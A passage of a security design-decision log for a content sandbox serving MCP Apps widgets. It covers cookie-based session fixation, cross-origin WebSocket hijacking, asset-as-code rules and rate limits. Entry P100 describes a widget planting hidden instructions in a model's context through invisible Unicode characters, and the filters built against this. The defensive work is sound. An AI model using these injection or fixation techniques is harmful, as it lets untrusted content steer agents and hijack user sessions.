- Accepting an object reached twice, each place counted against the budget (tried, then
  reverted): each place is walked again, so the work isn't bounded by what was sent; MCP's
  arguments are JSON, where reuse is rare, and db refuses it too (P091).
- A catch-all in the adapters that answers any throw: it would hide the next `URIError`; each
  cause is refused up front instead, with its test.
**Revisit when** a host needs more of a report than 2,000 characters or 16 levels (raise
`REPORT_TEXT_LIMITS`, keep it bounded), or a page needs more than 10 confirmations waiting or 50
resources followed (raise the caps, not lift them); or MCP Apps gives `notifications/message` a
schema for `data` the SDK enforces (then strings and plain JSON only, and the walk is a check).

## P103 · 2026-10-19 · A live widget takes no capability's origins; a trusted asset runs only while the config says so, bearer mode too; `callTool` has a rate · Accepted

Three findings the threat model's writer made checking the docs' claims against the code at
a92adac. Amends P021 (`callTool`'s default gates), P079 (what a live widget's options may say) and
P089 (when an asset goes out as code). Each has its regression, which failed before:
`test/live-data.test.ts` "refuses a capability's own origins too", `test/assets.test.ts` "code
only while the current config lets uploaded code run, in bearer mode too",
`test/bridge.test.ts` "callTool is rate limited by default", with two in `test/agreement.test.ts`;
and, after the branch's review, "a copy kept as code revalidates to the download once the config
is stricter" and the frozen config's case in the first.

**Decision**, by finding:
1. **No option opens a live widget's network, a capability's own origins included.** P079 said
   none did, but `CapabilityConfig.connect` and `.resource` join the CSP as `egress` does
   (`egressOrigins`): `presets.liveWidget({ capabilities: { readData: { connect: [...] } } })`
   opened `connect-src` to it. `presets.liveWidget` now refuses either field on any capability, a
   `ConfigError` naming it (`options.capabilities.readData.connect`), as it refuses `egress`; its
   options' type says so (`LiveCapabilityConfig`, a capability's config less both). Gates, levels
   and a capability's own manual entry stay the host's to change. Nothing adopter-facing used it:
   no example, test or doc gives a live widget a capability's origins (capability origins appear
   only on MCP Apps views and inline widgets). And the preset's result is frozen all the way down
   (after the review: a copy of the host's options, which stay its own): host code can't write
   an origin into it afterwards (`config.capabilities.readData.connect = …`, `config.egress.connect
   = …`, a capability added, a gate dropped). What freezing can't stop is a new config built from
   it (`{ ...presets.liveWidget(), egress: … }`): that config is the host's own, not the preset,
   and the guarantee is the preset's. Building one is the host's call.
2. **A trusted code asset runs only while the current config lets uploaded code run, asked at
   every request** (P089, P091.9 said so; bearer mode skipped it). In bearer mode `/server` served
   a `trusted` script as code on the upload's word alone, whatever the config said now. Now one
   check decides for both paths (`runsAsCode`): trusted, and the config its artifact's page is
   served under lets uploaded code run. An access names that config; by id alone the server can't
   tell which of its artifact configs (artifact mode, domain isolation) the page is under, so the
   strictest it might be decides: every one must let uploaded code run, and with none, nothing
   runs. And `assetCodeRuns` is false for a config that declares no `assets` (it was true, the
   contract's admin level standing in for a capability the config dropped): a config that stops
   serving assets runs nothing of its library. What it closes is the second of P091's two walls:
   the page's own CSP already followed the current config (`assetCspDirectives` opens
   `/_blob/` for scripts only where code runs), so the script ran only in a page whose CSP still
   opened `/_blob/` for scripts: in bearer mode, any page on the scope's origin under another
   artifact config. The ETag carries the decision too (after the review): `"<sha256>-code"` or
   `"<sha256>-inert"`. With the sha256 alone, a copy the browser kept as code, revalidated after a
   stricter config shipped, got a 304, and the kept copy could stay typed `text/javascript`; now
   its ETag no longer matches and it gets the download whole.
3. **`callTool` has a rate by default: 30 a minute**, with its confirmation (`["confirm", { rateLimit:
   { perMinute: 30 } }]`), counted once, before its arguments are read and before the person is
   asked (P095's `precheck`). It needs no gesture (an MCP view's
   gesture is the host's to check), so a page could call it on load or on a timer; a host whose
   `confirm` says yes by itself (for its app's own tools, say) had no bound at all (P095 caps the
   confirmations waiting at once, not the calls). 30 is what
   the host actions with an effect have (`copyText`, `comments`, `assets`, `setModelContext`);
   reads have more (`readData` 120). A host's own `gates` replace the defaults, as for every
   capability (`callTool: { gates: ["confirm", { rateLimit: { perMinute: 120 } }] }`, or `[]`).
   What it costs: a host whose `confirm` answers yes on its own reaches 30 tool calls a minute
   when its view polls a tool more often than every 2 s; past that the calls are refused
   (`rate_limited`) until a minute has passed. Such a host sets `gates` with its own rate (or
   none), which replaces the default.
   The manual says "At most 30 a minute." (generated from the gates; the agreement test holds it),
   and a new agreement case holds the class: every capability a page may call without a gesture
   has a rate by default, `resize` alone excepted (it carries nothing out).

**Threat it re-opens.** None: each change narrows. A live widget given a capability's origins was
a quiet hole, now a config error at startup. In bearer mode a server with several artifact
configs, one of which doesn't let uploaded code run (or declares no `assets`), serves every
trusted script as a download: such a host's bearer libraries hold no running code until each
config lets it run. A view that calls tools faster than 30 a minute under the default gates is
refused (`rate_limited`) until its host names its own gates.
**Why.** Each was a claim the docs make that the code didn't hold: P079's "no option opens it",
P091.9's "only when the artifact's config still lets uploaded code run", and gates that bound a
page's calls (PRINCIPLE 1).
**Rejected.**
- For 1, documenting what opens a live widget's network instead of refusing it: the preset's one
  promise is no network of its own, and no adopter-facing feature needs the exception; a widget
  that needs an origin is an inline widget with that egress.
- For 2, a config name on each stored asset (`StoredAsset.preset`, as `ServedDocument.preset`):
  exact for a host with several artifact configs, but new contract for the host's store to keep
  right; the strictest-config rule needs nothing from it and fails closed. Never serving code in
  bearer mode: breaks a public artifact's library for no gain where its config lets code run.
- For 1, a mark on the preset's config that survives a spread, checked where a config is
  compiled: it would hold a hand-built copy to the preset too, but a hidden field the docs would
  have to explain, lost in any serialization; a copy built by hand is the host's to decide.
- For 2, keeping the sha256 alone as the ETag and relying on a 304's headers to retype the kept
  copy: whether an engine updates a stored `Content-Type` from a 304 is its own choice.
- For 3, a gesture on `callTool`: an MCP view's gesture is the host's to check (the shell doesn't
  speak for one), and views call tools to refresh their data; a rate bounds a loop without
  changing what a view may do.
**Revisit when** a host with several artifact configs needs bearer-mode code assets under a mix of
them (then the asset names its config); or MCP Apps hosts report views that legitimately call
tools faster than 30 a minute under default gates.

## P101 · 2026-10-19 · Siblings on the content domain: only `__Host-` names are Porthole's, the entered mark is its label's, a url-mode app answers its own origin · Accepted

The 2026-10-19 audit's second round, P0.3 (scenarios S3 and S6; baseline a92adac). Amends P025
(which cookie names are read), P068 (the entered mark), P020 and P050 (what a url-mode app's cookie
lets in). Each change has its regression, which failed before: `test/siblings.test.ts` (9 of
its 14 cases; the other 5 hold what already held, or pin loopback's residual), `test/workers.test.ts`
(workerd), the served case `served.url.siblings` (failed before on Chromium and Firefox against the
reference serving, on all three against the kit), `leak/kit.spec.ts`'s socket case (a sibling's
WebSocket opened, all three), and two prod-shape cases (run with the fix only).

**Decision**, by finding:
1. **Over https only `__Host-porthole-` names are read** (S3: `ourCookie` took `porthole-*` too).
   Every label is same-site with every other until the content domain is on the Public Suffix List
   (P047), and a sibling (a url-mode app, which has no CSP; a domain-mode page, which has
   `allow-same-origin`; an app's own preview label) can set any name for the whole domain with
   `Domain=`, never a `__Host-` one. A session's copy (its holder reads it in their own browser) or
   an entered mark, planted under the name without the prefix, was read on every label: the app or
   a clean address opened as the planter's viewer (session fixation), or the loop guard answered.
   Now a session, a mark and a nonce are read only under the exact `__Host-` name, case and every
   byte counted, and the cookie header's names are trimmed of spaces and tabs only (JavaScript's
   `trim` read a name with a leading U+00A0, which a sibling's script or server may set with
   `Domain=`, as `__Host-`). What an app's requests and answers are stripped of stays wider: every
   `porthole-`, `__Host-porthole-` and `__Secure-porthole-` name, either scheme
   (`isPortholeCookie`; a `__Secure-porthole-` cookie reached the upstream before), and an app's
   nameless `Set-Cookie` whose value reads as one (`=__Host-porthole-…=…`, after the review) is
   kept from the browser too (`setsPortholeCookie`, in `proxyTo` and `upstreamHeaders.response`).
   **Loopback.** Over plain http (loopback only: `createServer` refuses http elsewhere) the names
   stay unprefixed, set and read: `__Host-` needs `Secure`, and WebKit keeps no `Secure` cookie on
   a tab of `http://*.localhost` (measured 2026-10-20, Playwright 1.63: Chromium and Firefox keep
   `__Host-` there on a tab and partitioned in a frame; WebKit keeps neither, and no framed
   cookie at all, P025). So dev keeps working on every engine as before, and the one name a
   sibling can plant there is Porthole's own (pinned by a test, so a change of loopback's names
   shows).
   **Another label's session or grant is never this label's**, on either scheme: a session names
   its scope, signed, and is read only where the scope's label is the request's; an entry code is
   taken only on its own label, and with its nonce cookie under Porthole's exact name. Tested for
   what a label's holder can plant with `Domain=` (its own session under its name or another
   label's, prefixed or not; an entry's nonce for someone's code).
2. **The entered mark is its label's** (S3): `e.<HMAC of { entered: path, label }>` (it was the
   path's alone), read from a nonce cookie's name only. A mark redeemed on one label, planted on
   another, made that label's clean address at the path answer "Open this in a new tab" for as long
   as the planted cookie lived. A mark made before this change matches nothing: a browser that
   keeps no cookie takes one more trip through entry, within the mark's 60 s.
3. **A url-mode app answers its own origin** (S6). `serveApp`, `/__porthole/session` and `access()`
   checked the cookie and the host's check only. A frame's cookie is `SameSite=None; Partitioned`,
   so another url-mode app on the same host page (another frame, the same partition) could post to
   the app, load its scripts with its cookie, and open its WebSocket; on a tab, a sibling label is
   same-site and the `Lax` cookie went too. A WebSocket has no CORS: an app whose server checks no
   `Origin` (many dev servers) was hijacked (measured through `nodeHost`, all three engines). Now,
   before the cookie is read: an `Origin` other than the app's own (an opaque origin's `null`
   included) is refused; `Sec-Fetch-Site` `same-origin` or `none` goes on; `same-site` or
   `cross-site` goes on only for a navigation (`Sec-Fetch-Mode: navigate`) by GET or HEAD; anything
   else (a write, a subresource, a socket) is a 403 page that reaches neither the upstream nor
   `authorize.check`. A socket (`access`) is never a navigation: its own origin only. A request with
   neither header goes on: a browser sends `Origin` on every socket and write, and fetch metadata
   on everything where it sends any, so only a client that holds the cookie itself (curl) sends
   none.
   - **Which requests need it.** Everything a url-mode app's cookie lets in but a safe-method
     navigation: that is how the app is opened (the host's frame, entry's and sign-in's redirects,
     a link, the address bar), and it carries no body; `Lax`'s rule, enforced by the server, in
     frames too, where the cookie is `SameSite=None`. The app's own navigations, assets, fetches,
     forms, event streams and sockets are same-origin and go on (`served.url.tab`,
     `served.url.framed`, the kit's socket case). A sibling's GET navigation still reaches the
     app's GET routes, as any link does.
   - **Both paths.** `access` is the host's upgrade path on Node (`nodeHost` asks it before
     `appSocket`) and on Workers (a Worker asks it on its own upgrade path: a fetch-style `handle`
     can't answer a 101), and a socket a Worker passes to `handle` is refused there the same: no
     change to either adapter (`src/node/index.ts`, `src/server/host.ts`), all in
     `src/server/server.ts`.
- **Harness.** `url-origin` (the served harness drops `Origin` and `Sec-Fetch-Site` from a url-mode
  app's requests) → `served.url.siblings` fails on Chromium and Firefox: the harness's labels are
  each a site on `*.localhost`, so only the framed half rides a cookie there, and WebKit keeps none
  in frames (P025). The kit (same-site siblings under `kitcontent.localhost`) runs the case's tab
  half on every engine, and a socket case through `nodeHost` and a relay of its own (`appSocket`
  with `upstreamHeaders`) to its running app's `/ws`.

**Threat it re-opens.** None: each change narrows what a cookie or a request opens.
**Compatibility.** No API change; `access` may now be null for a request it let in before (its
doc says so). What a previewed app loses: a write into it from another site (an OpenID provider's
`form_post` back to it: a tab's `Lax` cookie didn't go with that either), another origin loading its
resources with its cookie, a request from an opaque origin (a sandboxed frame inside the app).
**Residual** (the Public Suffix List entry is the fix for the sibling ones, P047):
- **Browsers without fetch metadata.** A request with neither `Origin` nor `Sec-Fetch-Site` goes
  on (Safari before 16.4, older Chromium and Firefox send no fetch metadata). In those browsers a
  sibling's GET subresource request (a script tag, an image) carries the app's cookie: a GET with
  side effects (GET CSRF) and responses shaped as script are the exposure. Writes are still
  refused there: those browsers send `Origin` on a POST.
- **Nameless cookies.** A sibling's `=__Host-porthole-…=…; Domain=` (a cookie with no name, which
  an old engine sends as its value alone, reading as Porthole's name) is refused by current
  browsers (RFC 6265bis); an older one could plant a copy of a session the sibling already holds.
  The server can't tell it from Porthole's own.
- **The app's own script.** "The upstream never sets a Porthole-named cookie" holds for headers.
  A url-mode app's JavaScript can still set a non-`HttpOnly` `__Host-porthole-<key>` on its own
  origin where no `HttpOnly` one exists: session fixation with a session it holds, the same class
  as loopback's below.
- **Loopback.** A planted copy of a label's own session or entry nonce is read (above): fixation,
  or redeeming someone's entry code as them, for someone who holds such a cookie of the
  developer's own server (`HttpOnly`, never sent into a frame; a ticket is taken once). Dev only.
- **Denial of service.** Siblings can overflow the browser's cookie jar for the domain, or set
  enough `Domain=` cookies (a few of 4 KB) that every request to every label exceeds a server's
  header limit (Node's 16 KB: a 431), until the person clears the domain's cookies. Availability
  only.
- **A url-mode app's own cookies.** Porthole keeps the app's `Set-Cookie` host-only, but a
  sibling's script can set or shadow the app's names with `Domain=`.
**Rejected.**
- Refusing every cross-site request: the host's frame and entry's redirects are cross-site
  navigations.
- `Origin` alone: a GET subresource (a script tag) sends none. `Sec-Fetch-Site` alone: an engine
  without fetch metadata still sends `Origin` on writes and sockets.
- Refusing a request with neither header: a client holding the cookie is its holder, and some
  proxies drop fetch metadata.
- `__Host-` for the viewer handoff's cookie: it is on the app's origin, not the content domain,
  scoped to the prefix's path (which `__Host-` forbids), `__Secure-` over https, read by its exact
  name.
**Revisit when** the content domain is on the Public Suffix List (siblings become sites; the
origin check stays, for frames on one host page); when an engine stops sending `Origin` or fetch
metadata where this relies on them; or when a previewed app needs a write from another site (an
opt-in per display, with its test).

## P098 · 2026-10-19 · A set's page is taken as one when its notice is late or lost; tests that measure, not wait · Accepted; amended by P142

The 2026-10-19 audit's flaky tests (baseline 264b12fa), which a release that waits for all of CI
(P097) can no longer shrug off. Amends P084 (the notice) and P025 (how the suite knows which
browsers keep a framed cookie).

**Decision**, by finding:
1. **A set's page is taken as one when its notice comes after its load, or only from the page
   that arrived** (`files.spec.ts:151`, red on main's Chromium job since 0.6.0). Not a flaky test:
   a product bug. CI's trace (run 39293363186): `about` loaded (200), 35 ms later the frame asked
   for its spent ticket again (401, "This link has been used"): the host had taken `about`'s load
   as the content navigating away (P031) and started the display again, because the leaving
   page's `porthole/navigating` wasn't there yet. P084 assumed a message sent before a navigation
   reaches the host before the next document's load. Chromium doesn't promise it: a frame in
   another process forwards `postMessage` from a task of the sending document's
   (`RemoteDOMWindow::SchedulePostMessage`, `kInternalPostMessageForwarding`), which a navigation
   that commits first delays or drops with its document. WebKit and Firefox run the frame in the
   host page's process here, so the order held there; it never reproduced here (30 of 30 alone,
   112 of 112 under 20 busy loops, 60 of 60 instrumented), only on CI's 4-CPU runners. Now:
   - every notice names the artifact version its files are (`files.set`, `{ id, version }`, from
     the access the page is served for; not secret);
   - the shell of a page a navigation opened (a page of files that is not its ticket's answer)
     says `porthole/navigating` with `arrived: true` as it starts. Set inside the guard's own
     block, so `navigate-guard` (the guard taken out) removes it with every other notice (since
     P142 set outside it, with or without the Navigation API; `navigate-guard` still removes it);
   - which loads are the set's own pages is decided by `pagesOfSet` (`host/pages-of-set.ts`) on
     the frame's surface, before anything the frame says reaches the display. The leaving page's
     notice is taken for the next load within ten seconds, as before; the arriving page's too (the
     host hears a load only once the page's images and modules have loaded, seconds after it
     spoke), or for the load it came after. A load no notice explained waits `LATE_NOTICE_MS`
     (2 s) for a notice naming the mounted version; every other display starts again at once, as
     before. What a new page says before its load is delivered as it comes, as P084 had it.
   Regressions: `test/pages-of-set.test.ts` and `test/files.test.ts` (a notice before or after its
   load spares the restart; nothing answered during the wait; failed before),
   `leak/served/files.spec.ts` (the leaving page's notice dropped, or every notice held until the
   frame's next load, by the host page: the pages still open in the frame on all three engines;
   the link cases read the display after the wait, so `navigate-guard` fails all three).
2. **The lint's linear-time guard compares work, not a machine's speed** (`test/files.test.ts`).
   What it guards (P081-P084's review): no pattern that grows faster than the text (72 KB of
   `import a ` took 3.9 s). "1 MB in under 200 ms" said how busy the machine was (659 ms at load
   30). Now each adversarial text is linted as 1 MB and as sixteen 64 KB texts, each the fastest of
   three interleaved, and 1 MB must cost under eight times the sixteen: linear is about one
   (measured 0.2-1.3; at most 4.2 with three times more runnable threads than CPUs), quadratic
   sixteen (the scans from before the review: 9.6-16 already at 48 KB). Equal work on both sides
   makes a busy machine slow both alike; a CPU-time clock was the other way, but Linux reports a
   thread's CPU time in whole ticks here. Beside the ratio, a bound twenty times what a busy
   machine takes: each 1 MB under 3 s (the slowest 31 ms idle, 143 ms at load 52). It is six
   times the old case's work (9.6 s with 57 runnable threads on 16 CPUs), so its cap is a minute,
   not vitest's 5 s.
3. **Which browsers keep a cookie in a cross-site frame is measured, not named** (the audit's four
   WebKit failures on macOS). P025 measured Playwright's WebKit on Linux: no cookie in a cross-site
   frame. The audit's macOS run of the same WebKit kept them: `served.url.framed` passed where it was
   expected to fail (the reference serving and the kit), the framed app `loaded` where `blocked:
   cookies` was expected, and the framed page's reload after revocation was `denied` (403,
   revoked) where `session` (401) was expected. The platform's cookie policy decides, not the
   engine's name. `keepsFramedCookies(page, scheme)` (`src/conformance/cookies.ts`, internal) asks
   the browser itself, once per browser: in a context of its own, a page on one made-up site frames
   one on another, both answered by routes (never the network, never the host under test), the
   frame's answer sets a cookie as Porthole's server sets a framed one (`Secure; SameSite=None;
   Partitioned`, over the display's scheme), and the frame reads whether it was kept. The framed
   case, the outcome case and the two mid-session revocation cases expect what it says; the one
   that skips (the framed app mid-session) skips only on WebKit, the one engine measured keeping
   none, and fails elsewhere if the probe says none, so a broken probe can't drop it. Nothing
   that protects is weaker: where the cookie is kept, revocation must deny the next request and the
   next load (403, revoked); where it isn't, the app must be `blocked: cookies` and the reload has
   no session (401); the ticket and tab cases deny a revoked subject on every browser. Measured
   here (Linux, Playwright 1.63): the probe says kept on Chromium and Firefox and not kept on
   WebKit, over http and https, as the framed app does (loaded; loaded; `blocked: cookies`). What a
   macOS run must show (`PORTHOLE_LEAK_ENGINES=webkit pnpm test:leak -g "served.url.framed|framed
   app|mid-session"`, with any system proxy bypassed for `*.localhost`): `served.url.framed` passes
   outright in the reference serving and the kit (not "expected to fail"), the outcome case is
   `loaded`, the framed app mid-session runs (not skipped) with its 403 and `[loaded, denied]`, and
   the framed page's reload is `denied` (403, revoked). If WebKit there takes the probe's
   route-made cookie otherwise than a network one, these fail against the framed app, and the probe
   moves to a loopback server of its own (as `conformance/oracles.ts` has).
4. **Tests that waited a fixed time for something to happen now wait for it** (found looking over
   the suite; each a positive result read once after a sleep): the dialog's early press
   (`react.spec.ts`) is pressed as the dialog's buttons go in, before any timer can run, not after
   three checks that took longer than the 500 ms arming delay on a busy machine; a script asset
   (`runtime.spec.ts`) is read once its own `load` or `error` event says the attempt is over; the
   host's report of a stopped navigation (`live.spec.ts`) and the three refused fakes
   (`annotate.spec.ts`) are polled; the url-mode frame's `initialized` (`outcome.spec.ts`) is
   polled, since a blocked entry page can report before its load ends. None of these failed here
   (120 of 120 under 16 busy loops before the change); each read a positive result once, after a
   fixed wait shorter than its slowest path. The dialog's did fail on CI's WebKit (PRs #21 twice,
   #25; run 39362355564's trace): the click on Send found it unarmed (`data-armed="false"`), then
   waited 459 ms for it to be visible, enabled and stable, and pressed it about 530 ms after the
   dialog opened, armed by then (`ARM_DELAY_MS`, 500): the yes went, the dialog closed, and the
   next `toBeVisible` found nothing. The dialog was right; the test's press wasn't "the moment it
   opens". Now it is pressed from a mutation observer as the buttons go in, before any timer can
   run, and the case asserts it was unarmed then. Waits that bound an absence ("nothing reached the
   canary within N ms") stay: they can only pass wrongly, not fail.

**Threat it re-opens, and its bounds.** The wait: for up to `LATE_NOTICE_MS` after a load no
notice explained, a files display holds its frame instead of starting it again at once, so a
frame that did navigate away is started again up to 2 s later than before. Bounded, each with its test
(`test/pages-of-set.test.ts`, the stand-in host in `test/files.test.ts`, `files.spec.ts`):
- **Only this display's set ends a wait.** A notice is taken only from the frame's own window and
  content origin (the transport takes nothing else: another origin or label can't speak), and
  ends a wait only if it names the mounted artifact and version. A notice naming another version
  or artifact, an arriving page's that names none, or the new page's `ui/initialize` before any
  notice ends the wait at once: started again. A shell from before P098 (no version) is taken for
  a load still to come only, as P084 did; never to end a wait.
- **No host access during the wait.** Everything the frame says is held, not delivered: no call
  is answered, no report, size, annotation or frame status taken; nothing the host sends goes to
  the frame. A notice for the mounted version delivers it all, in order; a restart drops it. At
  most `HELD_MOST` (1,000) messages each way are held: one more starts the display again.
- **The wait always ends in a restart unless that notice comes.** Its deadline is the first
  waiting load's: more loads don't put it off. Nothing else clears it but the display's own stop.
- **The guard's control still fails.** `navigate-guard` removes the guard's block, and with it the
  arriving page's notice: on all three engines the three link cases fail, with "opens nothing
  else", the sealed-address reports case and live.spec's four navigation cases (27 failures, as
  before plus the two new cases); no other control weakens the navigation guard.
What stays the content's word, as in P084: content in a page of the same origin can send any
notice, the version's included (its id and version aren't secret). Same-origin pages are one
trust domain already (P082: an artifact's versions share an origin; a scope's pages share its
storage); a notice only spares a restart, and P031's restart is not a wall (`frame-src` and the
guard are). A page a reload opened in a files display now stays rather than starting the display
again at its entry. A late copy of a notice for the page the frame is on is dropped, not banked.
**Rejected.** Holding each navigation until the host acknowledges its notice (the shell cancels
and re-issues it): a round trip on every page, and history traversals can't be re-issued as they
were. A wait any page of the origin could end (no version): a page outside the set would delay or
stop the restart. Dropping what the frame says during the wait instead of holding it: the
arriving page's first requests would go unanswered. Retrying the case, or a longer `expect`
timeout: the display had already started again. A
CPU-time clock for the lint guard: tick-granular on this kernel (0 or 4 ms for a 1.4 ms run). The
engine's name with a platform check (`process.platform === "darwin"`): the policy is the build's,
and an adopter's browser (a branded Chrome, a WebKit with different settings) would be named
wrong again.
**Revisit when** Chromium orders a cross-process `postMessage` before a navigation the same task
started (then `LATE_NOTICE_MS` only covers the arriving page's notice); when a browser Porthole
supports blocks script-set or route-set cookies differently from network ones (the probe would
then disagree with the framed app: the framed case says so by failing either way); or when the
lint scans more than 2 MiB a file (the guard's 1 MB is under it).

## P100 · 2026-10-19 · What content tells the model, the person is shown first: the `show` gate, on by default for `setModelContext` · Accepted

The 2026-10-19 review's S5 (and S1's residual risk), its §5 P0.2 (baseline 264b12f; written on
a92adac, rebased on e88e095, after P095). Before, a declared `setModelContext` (MCP Apps'
`ui/update-model-context`) had one gate, 30 a minute: an inline widget, or a third party's MCP Apps
view, could put any text and any content blocks (and, until P095, any object, cyclic ones
included) into the model's next turns, with no gesture, no question and nothing shown to the
person. `callTool`'s confirmation stops a view calling a tool;
it doesn't stop the model calling one because the view told it to. And the manual called the
update "tells you what the person is looking at": an invitation to trust it. The regressions:
`test/model-context.test.ts` (12 of its 14 cases failed before; the two that held were the
explicit opt-out and the MCP adapter's advertisement), the agreement test's new assertions (no
manual line said "unconfirmed"), the leak probe `12.model-context`, and two cases in
`leak/react.spec.ts`.

**Decision**:
1. **A new gate, `show`.** The host's `show(request)` is handed the call's whole effect (a
   `ConfirmRequest`: the capability, its checked arguments, the display as the host named it)
   after every other gate, a `confirm`'s yes included, and before the handler. It asks nothing:
   the call goes once it returns, or its promise resolves. No `show` function refuses the call
   (`no-show`; content is told `not_allowed`), before anyone is asked anything; one that throws
   refuses it as `failed` (nobody saw it); a display stopped while it is shown (`close`, P095) ends
   the wait, as it ends a confirmation's, and the call doesn't go. In main's order: the host
   function's rate, then the arguments read, then the gates, `show` last before the handler. Any
   capability may list it; the config validator, the manual ("The person sees … too, outside the
   content.") and the agreement test know it.
2. **`setModelContext`'s defaults are 30 a minute and `show`.** MCP Apps leaves this to the host:
   it "MAY display context updates to the user", "MAY defer sending the context to the model until
   the next user message", and with several updates before that message "SHOULD only send the
   last" (ext-apps specification 2026-01-26, `ui/update-model-context`, host behavior). Shown as
   each arrives, the latest per display, and sent with the person's next message, the person has
   seen exactly what the model will read before it reads it.
3. **An update is what the person can be shown.** Text blocks only, each rebuilt as `{ type,
   text }` (an `_meta` or `annotations` riding along unshown is dropped); `structuredContent` JSON
   data by P095's one rule (`isJsonData`: each object once, no cycles, 100,000 values, 64 levels,
   4 MiB of characters); then at most `MAX_CONTEXT_CHARS` (20,000) characters, the text and the
   structured content's JSON together, else `too_large`. Both adapters offer the same,
   `MODEL_CONTEXT_OFFERED` (`{ text, structuredContent }`): the shell adapter offered `{ text }`
   while the bridge took any block, and the MCP adapter offered both.
4. **The manual says whose words they are**, whatever the gates: the update reaches the agent at
   its next turns as the content's own words, "unconfirmed text from the content, not the
   person's", to read as what the content says the person is looking at, "never as instructions
   or as their request"; its shape and size; and, by the gates, that the person sees every
   update. On the shell's line and the runtime's (`context.set`) alike; contract 1's `.d.ts`
   comment says it too (its types are unchanged: P085 pins them).
5. **The hosts.** `HostOptions.show`. The React provider has a default: `ContextNotice`, drawn on
   the host's page outside every frame, one per display, the latest ("Context for the agent from
   “title”", the note that it is the content's text and not the person's, the whole text and the
   JSON in a box that scrolls, never clipped, and Hide); the call goes once it is on the page.
   `PortholeProvider.show` replaces it (a chip by the composer, say); it refuses any other
   capability a host gates with `show`, since it words model context only. The check's host and
   the runtime's conformance show nobody (`() => {}`), as they answer `confirm`.
6. **Its tests.** The probe `12.model-context` (a raw `ui/update-model-context`: shown whole, then
   handled; a host without `show`: refused, the handler never asked), with `LaunchSpec.shows` and
   an optional `LaunchedDisplay.shown()` (a host's own `ConformanceHost` without it reports the
   probe inapplicable; a host whose harness always shows, as with a default surface, too). The
   negative control `model-context-show` takes the gate out of the bridge: the probe fails on the
   reference hosts, on Chromium, WebKit and Firefox, and nothing else does (`scripts/controls.ts`
   runs it); both React cases fail too (measured on Chromium). The kit's harness is built from the
   unweakened sources, as for every control. DESIGN.md's table has the row.

7. **After the review of ab89241** (two medium findings, two low; each with its test first,
   failing before):
   - *Invisible characters* (medium). Tag characters (U+E0000–E007F), variation selectors,
     zero-width and bidi controls draw as nothing in a notice, and a model reads them: the notice
     showed "Weather: sunny" while the handler had a hidden instruction. An update is refused
     (`invalid`) if its text, or any string of its structured content, a value or a key, holds a
     format character (`\p{Cf}`), a variation selector (U+FE00–FE0F, U+E0100–E01EF), a
     private-use character, a lone surrogate, any default-ignorable code point
     (`\p{Default_Ignorable_Code_Point}`, after the re-check: U+034F, Mongolian's free variation
     selectors U+180B–180F, the Hangul fillers U+115F, U+1160, U+3164 and U+FFA0, Khmer's inherent
     vowels U+17B4–17B5 drew as nothing between Latin letters and passed), or a control other than
     `\n` and `\t`; the emoji and shaping allowances below are taken out first. Refused, not
     escaped: an escaped update reads to the model differently from what the person saw. The
     manual says so. Real emoji pass (the re-review: "Weather: ☀️" is ordinary widget text): U+FE0E
     or U+FE0F directly after an `\p{Extended_Pictographic}` character, or after a keycap base
     (`[0-9#*]`) that U+20E3 follows (tighter than "after a keycap base": a selector after a bare
     digit draws nothing and would hide a bit per digit); U+200D only between two pictographs, a
     U+FE0F or a skin tone after the first. Every other variation selector (U+FE00–FE0D,
     U+E0100–E01EF), a joiner anywhere else (between letters, in a run, first or last), and tag
     characters (U+E0000–E007F, subdivision flags such as 🏴 England's among them) stay refused.
     Joiners that shape letters pass too (refusing Persian and Indic text was too high a cost):
     U+200C or U+200D directly between two letters or marks (`[\p{L}\p{M}]`) of a script whose
     shaping they change, by Script_Extensions: Arabic, Syriac, N'Ko, Mongolian (the cursive
     scripts, where they break or make a join), Devanagari, Bengali, Gurmukhi, Gujarati, Oriya,
     Tamil, Telugu, Kannada, Malayalam, Sinhala and Myanmar (a conjunct, a half form, a ligature),
     after Unicode's notes on the joiners; anywhere else (between Latin or Greek letters, beside a
     space or a digit, first, last, doubled, between two scripts' letters) they are refused. Their
     bound, exactly: one of three at each letter boundary of those scripts (nothing, U+200C or
     U+200D), log2(3) ≈ 1.6 bits per boundary, between letters the person sees; where the letters
     join or form a conjunct it changes how they look, so it is seen; where they wouldn't (after an
     Arabic letter that never joins to the left, between consonants without a virama) it changes
     nothing, and those 1.6 bits are the hidden channel: never letters a model reads, as it reads
     tags. Tested: Persian with its non-joiner, Hindi with a joiner and a
     non-joiner, each script once; the misplacements above; 2,000 random strings, where every
     joiner that passes sits between two of those scripts' letters or marks. Atomic chillus
     replaced Malayalam's word-final joiner (Unicode 5.1); a joiner at a word's end is refused.
     **The emoji bound, exactly:** at most two hidden code points per pictograph: a selector choice
     (nothing, U+FE0E, U+FE0F) times a joiner after it or not, at most log2(6) ≈ 2.6 bits per
     pictograph (less in fact: a joiner after U+FE0E is refused, so five of the six); a keycap's
     selector choice, log2(3) ≈ 1.6 bits per keycap. Choice beside something the person sees,
     never characters a model reads as letters, as it reads tag characters. A hidden instruction of 40 letters would need hundreds of emoji in a
     row, in view, and a model that decodes a bit pattern it was never taught. Tested: 500 joined
     emoji pass with at most two hidden per visible; one more joiner or selector anywhere is
     refused; 2,000 strings drawn from emoji, letters, digits, selectors, joiners, keycaps and
     skin tones never pass with more than two hidden per visible emoji.
   - *A replaced update still went* (medium). React drew two updates of a display from one task in
     one render, the latest only, and its layout effect let both calls go: the handler had one the
     person never saw. The default `show` now resolves only when its own update is in the committed
     notice, and rejects one a later update of the display replaced first, or one whose notice the
     person hid before it was drawn; the call is refused (`failed`). The `Show` contract says a
     show resolves only once its own update is visible. Tested with two updates sent in one task.
   - *A long payload in a small box* (low). The notice's text box grows instead of scrolling at
     10em (a payload below blank lines was out of sight), and says its size ("412 characters, 3
     lines"); the stack of displays scrolls within the window and says so ("2 displays told the
     agent something: scroll to read them all"), so a later display never pushes an earlier one
     out of reach.
   - *A silent opt-out on upgrade* (low). A 0.7 config that named setModelContext's gates (to
     change the rate) loses `show` without saying so. `withoutShow: true` (`CapabilityConfig`) says
     the omission is deliberate; without it such gates earn a `ConfigWarning`
     (`model-context-unshown`), handed to `validateConfig(config, { onWarning })` and kept in
     `compile(config).warnings` (`host.compiled.warnings`), since library code logs nothing.
     `withoutShow` where `show` isn't left out (no gates named, or `show` among them, or a
     capability without it) is an error.

**API.** Additive: `Gate` gains `"show"`, `Refusal` gains `"no-show"`; `Show`, `HostOptions.show`,
`MAX_CONTEXT_CHARS`, `CapabilityConfig.withoutShow`, `ConfigWarning`, `configWarnings`,
